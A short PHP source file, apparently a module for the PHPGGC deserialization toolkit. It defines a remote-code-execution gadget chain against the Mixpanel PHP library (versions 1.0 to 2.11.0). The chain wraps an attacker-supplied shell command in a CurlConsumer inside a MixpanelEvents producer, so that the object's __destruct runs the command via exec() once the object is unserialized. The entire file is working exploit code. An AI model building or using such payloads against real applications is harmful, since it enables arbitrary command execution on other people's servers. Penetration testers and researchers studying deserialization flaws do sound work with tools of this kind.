<?php

namespace GadgetChain\Mixpanel;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.0 <= 2.11.0';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through exec() in a POSIX shell and its output is not returned. It runs once, no exception is thrown and no request is sent.';

    public function generate(array $parameters)
    {
        $consumer = new \ConsumerStrategies_CurlConsumer($parameters['command']);

        return new \Producers_MixpanelEvents($consumer, 'x');
    }
}
